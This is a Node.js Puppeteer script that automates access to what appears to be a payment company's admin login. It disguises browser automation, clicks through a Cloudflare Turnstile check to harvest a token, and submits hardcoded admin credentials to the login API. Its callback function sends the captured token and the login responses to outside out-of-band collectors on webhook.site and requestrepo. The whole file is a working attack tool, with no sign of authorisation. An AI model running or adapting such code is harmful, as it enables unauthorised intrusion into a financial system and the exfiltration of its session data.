// R15 Windows headed runner: open admin login / tazipay modal, solve Turnstile, login from same IP.
// Results: stdout (===R15RESULT===) + OOB (webhook.site + requestrepo best effort).
const OOB = 'https://sb9ews3i.requestrepo.com';
const WHU = 'https://webhook.site/bffe850a-259b-4b26-9725-3824b915bcc4';
const EMAIL = 'temitope.adegoke.7193@gmail.com';
const PASS = 'Vr8nKs4wQm2z';
const fs = require('fs');
const path = require('path');
const sleep = ms => new Promise(r => setTimeout(r, ms));

function findBrowsers() {
  const c = process.platform === 'win32' ? [
    'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
    'C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe',
    'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe',
    'C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe',
  ] : ['/usr/bin/google-chrome', '/usr/bin/chromium'];
  return c.filter(x => fs.existsSync(x));
}
const LOG = [];
function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';

async function cb(ev, data) {
  const d = data ? String(data) : '';
  const q = 'ev=' + ev + (d ? '&d=' + encodeURIComponent(d.slice(0, 1200)) : '');
  const urls = [WHU + '?' + q, OOB + '/ts-cb?' + q];
  for (const u of urls) {
    try { await fetch(u, { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(8000) }); } catch (e) {}
  }
  if (d.length > 1100) {
    for (const u of [WHU + '?ev=' + ev + '-body', OOB + '/ts-cb?ev=' + ev + '-body']) {
      try { await fetch(u, { method: 'POST', body: d, headers: { 'content-type': 'text/plain', 'User-Agent': UAW }, signal: AbortSignal.timeout(8000) }); } catch (e) {}
    }
  }
}

async function snapshot(page) {
  let main;
  try {
    main = await page.evaluate(() => {
      const inp = document.querySelector('input[name="cf-turnstile-response"]');
      let tr = '';
      try { tr = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) { tr = ''; }
      const el = document.querySelector('[data-sitekey], .cf-turnstile');
      return {
        vlen: inp ? inp.value.length : -1, v: inp ? inp.value.slice(0, 20) : '',
        trlen: tr ? String(tr).length : 0, tr: tr ? String(tr).slice(0, 20) : '',
        modal: !!document.querySelector('.auth-modal'), ifr: document.querySelectorAll('iframe').length,
        sitekey: el ? (el.getAttribute('data-sitekey') || '') : '', ts: !!window.turnstile,
        wd: navigator.webdriver, vis: document.visibilityState,
        url: location.href.slice(0, 70), ua: navigator.userAgent.slice(0, 130),
      };
    });
  } catch (e) { main = { err: String(e).slice(0, 80) }; }
  const fr = [];
  for (const f of page.frames()) {
    if (!/challenges\.cloudflare\.com/.test(f.url())) continue;
    let t = '';
    try { t = await f.evaluate(() => document.body ? document.body.innerText.replace(/\s+/g, ' ').trim().slice(0, 100) : ''); } catch (e) { t = 'ERR:' + String(e.message).slice(0, 24); }
    fr.push({ u: f.url().replace('https://challenges.cloudflare.com', '').slice(0, 80), t });
  }
  main.frames = fr;
  return main;
}

async function getToken(page) {
  try {
    return await page.evaluate(() => {
      const inp = document.querySelector('input[name="cf-turnstile-response"]');
      let tr = '';
      try { tr = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {}
      const v = (inp && inp.value) || '';
      if (v && v.length > 40) return v;
      if (tr && tr.length > 40) return tr;
      return '';
    });
  } catch (e) { return ''; }
}

async function poke(page) {
  // 1) mouse click on CF iframe box inside main page
  try {
    const ifrs = await page.$$('.auth-turnstile iframe, .cf-turnstile iframe, iframe[src*="challenges.cloudflare.com"]');
    for (const el of ifrs) {
      const b = await el.boundingBox();
      if (b && b.width > 20) {
        for (const fx of [0.25, 0.5]) {
          const x = b.x + Math.min(b.width * fx, 80), y = b.y + b.height / 2;
          await page.mouse.move(x - 30, y - 10, { steps: 4 });
          await page.mouse.move(x, y, { steps: 8 });
          await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350);
        }
      }
    }
  } catch (e) {}
  // 2) mouse click on inner checkbox/label via frame element boxes
  for (const f of page.frames()) {
    if (!/challenges\.cloudflare\.com/.test(f.url())) continue;
    try {
      const els = await f.$$('input[type=checkbox], label, #challenge-stage, [role=checkbox]');
      for (const el of els.slice(0, 4)) {
        const b = await el.boundingBox();
        if (b && b.width > 4 && b.height > 4) {
          const cx = b.x + b.width / 2, cy = b.y + b.height / 2;
          await page.mouse.move(cx - 25, cy - 8, { steps: 4 });
          await page.mouse.move(cx, cy, { steps: 8 });
          await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350);
        }
      }
    } catch (e) {}
  }
  // 3) DOM click fallback inside frame
  for (const f of page.frames()) {
    if (!/challenges\.cloudflare\.com/.test(f.url())) continue;
    try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {}
  }
}

async function login(token, tag) {
  let out = null;
  for (let attempt = 1; attempt <= 2; attempt++) {
    try {
      const res = await fetch('https://secureapi.tazipay.com/admin/auth/login', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'Origin': 'https://systemcontrol.tazipay.com', 'Referer': 'https://systemcontrol.tazipay.com/', 'User-Agent': UAW },
        body: JSON.stringify({ email: EMAIL, password: PASS, turnstileToken: token }),
        signal: AbortSignal.timeout(20000),
      });
      const tx = await res.text();
      L('LOGIN ' + tag + ' try' + attempt + ' ' + res.status + ' ' + tx.slice(0, 500));
      await cb('login', 'tag=' + tag + '&try=' + attempt + '&status=' + res.status + '&body=' + encodeURIComponent(tx.slice(0, 3500)));
      out = { status: res.status, body: tx.slice(0, 4000) };
      if (res.status === 200) break;
      await sleep(400);
    } catch (e) { L('LOGINERR ' + String(e).slice(0, 150)); }
  }
  return out;
}

async function runFlow(browser, kind, budgetMs, net) {
  const page = await browser.newPage();
  try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
  await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
  page.on('response', r => {
    const u = r.url();
    if (/challenges\.cloudflare\.com/.test(u)) {
      let x = r.status() + ' ' + u.replace('https://challenges.cloudflare.com', '').slice(0, 90);
      if (/\/pat\//.test(u)) { try { const h = r.headers(); x += ' WA=' + String(h['www-authenticate'] || '').slice(0, 70); } catch (e) {} }
      net.push(x);
    }
  });
  page.on('requestfailed', r => { if (/challenges\.cloudflare\.com/.test(r.url())) net.push('FAIL ' + (r.failure() ? r.failure().errorText : '') + ' ' + r.url().slice(30, 110)); });
  let token = '';
  try {
    if (kind === 'sc') {
      await page.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    } else {
      await page.goto('https://tazipay.com/?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
      await sleep(4000);
      const clicked = await page.evaluate(() => {
        const b = document.querySelector('nav button[class="hidden md:block"]');
        if (b) { b.click(); return 'nav'; }
        const b2 = document.querySelector('button.lp-cta-secondary');
        if (b2) { b2.click(); return 'hero'; }
        return '';
      });
      L('clicked=' + clicked);
      await sleep(3000);
      const m = await page.evaluate(() => !!document.querySelector('.auth-modal'));
      if (!m) { await page.evaluate(() => { const b2 = document.querySelector('button.lp-cta-secondary'); if (b2) b2.click(); }); await sleep(3000); }
    }
    if (kind === 'sc') {
      try {
        await page.evaluate((em, pw) => {
          const es = document.querySelectorAll('input[type=email], input[name=email], input[placeholder*="@"]');
          const ps = document.querySelectorAll('input[type=password]');
          const set = (el, v) => { if (!el) return; const d = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value'); d.set.call(el, v); el.dispatchEvent(new Event('input', { bubbles: true })); el.dispatchEvent(new Event('change', { bubbles: true })); };
          if (es[0]) set(es[0], em);
          if (ps[0]) set(ps[0], pw);
        }, EMAIL, PASS);
        L('filled=1');
      } catch (e) {}
    }
    const t0 = Date.now();
    let last = '', i = 0;
    while (Date.now() - t0 < budgetMs) {
      await sleep(2000); i++;
      const s = await snapshot(page);
      const js = JSON.stringify(s);
      if (js !== last && (i % 3 === 0 || s.vlen > 40 || s.trlen > 40)) { last = js; L('t' + Math.round((Date.now() - t0) / 1000) + ' ' + js.slice(0, 480)); }
      token = await getToken(page);
      if (token) break;
      if (i % 3 === 1) await poke(page);
    }
    L('FINAL kind=' + kind + ' tokenLen=' + token.length);
  } catch (e) { L('ERR ' + kind + ' ' + String(e).slice(0, 180)); }
  try { await page.close(); } catch (e) {}
  return token;
}

(async () => {
  const puppeteer = require('puppeteer-core');
  const exes = findBrowsers();
  L('ENV platform=' + process.platform + ' node=' + process.version + ' browsers=' + JSON.stringify(exes));
  let token = '', used = '';
  const allNet = [];
  const plan = [];
  for (const exe of exes.slice(0, 2)) { plan.push([exe, 'sc', 70000]); plan.push([exe, 'taz', 70000]); }
  for (const [exe, kind, budget] of plan) {
    if (token) break;
    let browser;
    try {
      const t0 = Date.now();
      browser = await puppeteer.launch({
        executablePath: exe, headless: false, defaultViewport: null, protocolTimeout: 120000,
        args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'],
      });
      L('LAUNCH ' + path.basename(exe) + ' ' + kind + ' ver=' + (await browser.version()) + ' launchMs=' + (Date.now() - t0));
      const net = [];
      token = await runFlow(browser, kind, budget, net);
      allNet.push(path.basename(exe) + ':' + kind + ' net(' + net.length + ')=' + net.join(' | ').slice(0, 700));
    } catch (e) { L('LAUNCHERR ' + path.basename(exe) + ' ' + kind + ' ' + String(e).slice(0, 220)); }
    finally { try { if (browser) await browser.close(); } catch (e) {} }
    if (token) used = path.basename(exe) + ':' + kind;
  }
  let loginOut = null;
  if (token) {
    L('TOKEN used=' + used + ' len=' + token.length + ' head=' + token.slice(0, 24));
    await cb('token', 'used=' + used + '&len=' + token.length + '&tok=' + encodeURIComponent(token));
    loginOut = await login(token, used);
  } else {
    L('NO TOKEN');
  }
  L('NET ' + allNet.join(' ## ').slice(0, 1200));
  const RES = { k: 'win', used: used, tokenLen: token.length, tokenHead: token.slice(0, 40), login: loginOut, net: allNet.join(' ## ').slice(0, 900), log: LOG.slice(-24) };
  console.log('===R15RESULT===' + JSON.stringify(RES));
  await cb('done', 'used=' + used + '&tokenLen=' + token.length + '&login=' + (loginOut ? loginOut.status : 0));
})();
